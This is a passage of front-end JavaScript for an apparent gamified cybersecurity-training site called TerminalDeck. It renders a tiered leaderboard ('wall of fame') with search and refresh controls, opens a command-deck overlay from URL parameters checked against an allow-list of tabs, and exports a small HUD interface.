        tierGroups.forEach((grp) => {
          const bucket = sortedAll.filter((e) => getPubTier(e) === grp.key);
          if (!bucket.length && !grp.alwaysShow) return;
          renderedAny = true;
          const groupBox = SEC.el('div', { className: 'wof-cat-group' }, [
            SEC.el('div', { className: grp.headCls }, [
              SEC.el('span', { text: `${grp.title} (${bucket.length})` }),
              SEC.el('span', { text: dirTag })
            ])
          ]);
          if (bucket.length) {
            groupBox.appendChild(SEC.el('div', { className: 'wof-grid' }, bucket.slice(0, 18).map((e) => {
              const card = buildCard(e, globalRank, grp.key === 'gm');
              globalRank += 1;
              return card;
            })));
          } else if (grp.key === 'gm') {
            groupBox.appendChild(SEC.el('div', { className: 'wof-empty' }, [
              SEC.el('strong', { text: '🏆 The #1 Verified CISO Grandmaster Throne Is Open — Claim Your Spot!' }),
              SEC.el('p', { text: 'Complete all 150 real-world defensive cybersecurity challenges inside TerminalDeck to unlock official submission of your Name/Callsign, Role, Biography & Skills Obtained right here (zero real IP leaked).' }),
              SEC.el('div', { className: 'hud-btn-row' }, [
                SEC.el('button', { type: 'button', className: 'hud-btn hud-btn--primary hud-btn--sm', text: 'Launch 150-Quest Arena & Start Climbing →', onClick: () => openCommandDeck() })
              ])
            ]));
          } else {
            groupBox.appendChild(SEC.el('div', { className: 'wof-empty' }, [
              SEC.el('strong', { text: 'No challengers in this tier match your filter yet.' }),
              SEC.el('p', { text: 'Climb ranks inside TerminalDeck to appear live in this verified category!' })
            ]));
          }
          sectionsSlot.appendChild(groupBox);
        });

        if (!renderedAny) {
          sectionsSlot.appendChild(SEC.el('div', { className: 'wof-empty' }, [
            SEC.el('strong', { text: 'Live Challenger Telemetry Ready' }),
            SEC.el('p', { text: 'Open TerminalDeck, set your Operator Callsign in "MY PROFILE & FINISHED", solve your first quest ("hop 1"), and watch your verified rank appear live here!' })
          ]));
        }
      };

      searchIn.addEventListener('input', () => renderFiltered(searchIn.value));
      mount.appendChild(SEC.el('div', { className: 'wof-toolbar' }, [
        SEC.el('div', { className: 'wof-cat-pills' }, pubCatBtns),
        SEC.el('div', { className: 'wof-toolbar__actions' }, [
          sortSel,
          searchIn,
          SEC.el('button', { type: 'button', className: 'hud-btn hud-btn--ghost hud-btn--sm', text: '↻', title: 'Refresh Live Bulletin', onClick: () => hydratePublicWallOfFame() }),
          SEC.el('button', { type: 'button', className: 'hud-btn hud-btn--primary hud-btn--sm', text: '👤 Submit / Track Profile', onClick: () => openCommandDeck() })
        ])
      ]));
      mount.appendChild(sectionsSlot);
      renderFiltered('');
    });
  }

  document.addEventListener('DOMContentLoaded', () => {
    bindShellControls();
    startTelemetryClock();
    initPrivacyConsent();
    hydratePublicWallOfFame();
    try {
      const qs = new URLSearchParams(global.location.search || '');
      const openParam = String(qs.get('open') || '').toLowerCase();
      if (openParam === 'cyberdeck' || openParam === 'terminal' || qs.get('cyberdeck') === '1') {
        const tabParam = String(qs.get('tab') || 'shell').toLowerCase();
        const allowedTabs = new Set(['sysmon', 'shell', 'vdisplay', 'files', 'programs', 'network', 'satellites', 'threats', 'scan', 'settings']);
        const safeTab = allowedTabs.has(tabParam) ? tabParam : 'shell';
        setTimeout(() => {
          openCommandDeck({ autoOpenTab: safeTab, autoAuth: qs.get('auth') === '1' });
        }, 120);
      } else if (qs.get('reset') !== '1' && qs.get('shareloc') !== '1' && qs.get('nav') !== '1' && global.localStorage) {
        const savedV = JSON.parse(global.localStorage.getItem('fs_vdisplay_state_v1') || 'null');
        if (savedV && savedV.open && (savedV.visitorActive || isWorldViewerAuthorized())) {
          setTimeout(() => {
            openCommandDeck({ autoRestoreVDisplay: true });
          }, 80);
        }
      }
    } catch (_e) { /* ignore */ }
  });

  global.FS_HUD = Object.freeze({
    openCommandDeck,
    openSecurityMonitor,
    openOverlay,
    closeOverlay,
    showToast,
    playHudBeep,
    playHudSfx,
    getTerminalRole,
    isTerminalAuthorized,
    isFullWorldAuthorized,
    isWorldViewerAuthorized
  });
})(window);
